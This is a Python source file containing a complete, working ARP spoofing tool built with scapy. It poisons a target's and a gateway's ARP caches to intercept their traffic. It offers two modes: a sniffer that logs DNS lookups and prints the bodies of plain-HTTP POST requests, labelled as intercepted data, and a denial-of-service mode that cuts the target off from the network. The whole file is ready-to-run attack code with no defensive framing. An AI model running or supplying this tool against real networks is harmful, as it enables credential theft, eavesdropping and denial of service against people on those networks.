import scapy.all as scapy
from scapy.layers.http import HTTPRequest
import time
import sys
import threading
import subprocess
import platform
import os

def get_os():
    return platform.system()

def check_admin():
    try:
        is_admin = (os.getuid() == 0) if hasattr(os, "getuid") else ctypes.windll.shell32.IsUserAnAdmin()
    except AttributeError:
        import ctypes
        try:
            is_admin = ctypes.windll.shell32.IsUserAnAdmin() != 0
        except:
            is_admin = False

    if not is_admin:
        print("[!] Script must be run as Root/Administrator.")
        sys.exit(1)

def set_ip_forwarding(value):
    current_os = get_os()
    state_str = "ENABLED" if value == 1 else "DISABLED"
    try:
        if current_os == "Windows":
            state = "Enabled" if value == 1 else "Disabled"
            cmd = f'powershell "Get-NetIPInterface | Set-NetIPInterface -Forwarding {state}"'
            subprocess.run(cmd, shell=True, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        elif current_os == "Darwin":
            cmd = f"sysctl -w net.inet.ip.forwarding={value}"
            subprocess.run(cmd, shell=True, check=True, stdout=subprocess.DEVNULL)
        elif current_os == "Linux":
            cmd = f"sysctl -w net.ipv4.ip_forward={value}"
            subprocess.run(cmd, shell=True, check=True, stdout=subprocess.DEVNULL)
        print(f"[*] IP Forwarding {state_str} on {current_os}.")
    except Exception as e:
        print(f"[!] Failed to set IP Forwarding on {current_os}. You may need to do this manually.")
        print(f"    Error: {e}")

def get_mac(ip):
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast / arp_request
    for _ in range(3):
        try:
            answered_list = scapy.srp(arp_request_broadcast, timeout=2, verbose=False)[0]
            if answered_list:
                return answered_list[0][1].hwsrc
        except Exception:
            pass
    return None

def spoof(target_ip, target_mac, spoof_ip):
    packet = scapy.Ether(dst=target_mac) / scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    scapy.sendp(packet, verbose=False)

def restore(dest_ip, source_ip):
    dest_mac = get_mac(dest_ip)
    source_mac = get_mac(source_ip)
    if dest_mac and source_mac:
        packet = scapy.Ether(dst=dest_mac) / scapy.ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=source_ip,
                                                       hwsrc=source_mac)
        scapy.sendp(packet, count=4, verbose=False)

visited_domains = {}

def process_packet(packet):
    if packet.haslayer(scapy.DNSQR):
        try:
            url = packet[scapy.DNSQR].qname.decode('utf-8')
            current_time = time.time()
            if url in visited_domains and (current_time - visited_domains[url] < 5):
                return
            visited_domains[url] = current_time
            print(f"\n[DNS] User looked for: {url}")
        except:
            pass
    elif packet.haslayer(HTTPRequest):
        try:
            host = packet[HTTPRequest].Host.decode('utf-8')
            path = packet[HTTPRequest].Path.decode('utf-8')
            full_url = f"{host}{path}"
            print(f"\nUser visiting INSECURE site: {full_url}")
            if packet.haslayer(scapy.Raw):
                load = packet[scapy.Raw].load.decode('utf-8', errors='ignore')
                if packet[HTTPRequest].Method.decode() == "POST":
                    print(f"   [+] DATA INTERCEPTED: {load}")
        except:
            pass

def start_sniffer():
    scapy.sniff(filter="udp port 53 or tcp port 80", prn=process_packet, store=0)

def get_user_input():
    print(f"\n--- ARP SPOOFER TOOL ({get_os().upper()}) ---")
    target_ip = input("Enter Target IP: ")
    gateway_ip = input("Enter Gateway IP (or IP you want to spoof): ")
    print("\nSelect Mode:")
    print("1. DNS and Credentials Sniffer (http only)")
    print("2. DoS Attack")
    while True:
        choice = input("Choice (1/2): ")
        if choice in ['1', '2']:
            return target_ip, gateway_ip, choice
        print("Invalid choice.")

if __name__ == "__main__":
    check_admin()
    target_ip, gateway_ip, mode = get_user_input()
    print(f"\n[*] Resolving MAC Address for Target: {target_ip}...")
    target_mac = get_mac(target_ip)
    if not target_mac:
        print("[!] Could not find Target MAC. Host may be down or firewall blocking ARP.")
        sys.exit(1)
    print(f"    Target MAC: {target_mac}")
    print(f"[*] Resolving MAC Address for Gateway: {gateway_ip}...")
    gateway_mac = get_mac(gateway_ip)
    if not gateway_mac:
        print("[!] Could not find Gateway MAC.")
        sys.exit(1)
    print(f"    Gateway MAC: {gateway_mac}")
    try:
        if mode == '1':
            print("[*] Enabling IP Forwarding...")
            set_ip_forwarding(1)
            print("[*] Starting Packet Sniffer in background...")
            sniffer_thread = threading.Thread(target=start_sniffer, daemon=True)
            sniffer_thread.start()
        elif mode == '2':
            print("[*] DoS Mode: IP Forwarding DISABLED.")
            set_ip_forwarding(0)
        print(f"\n[*] Attack Started. Press Ctrl+C to stop.")
        packet_count = 0
        while True:
            spoof(target_ip, target_mac, gateway_ip)
            spoof(gateway_ip, gateway_mac, target_ip)
            packet_count += 2
            sys.stdout.write(f"\r[+] Packets Sent: {packet_count}")
            sys.stdout.flush()
            time.sleep(0.01)
    except KeyboardInterrupt:
        print("\n\n[!] Detected Ctrl+C. Cleaning up...")
        restore(target_ip, gateway_ip)
        restore(gateway_ip, target_ip)
        print("[*] ARP tables restored.")
        if mode == '1':
            set_ip_forwarding(0)
        print("[*] Exiting.")
        sys.exit(0)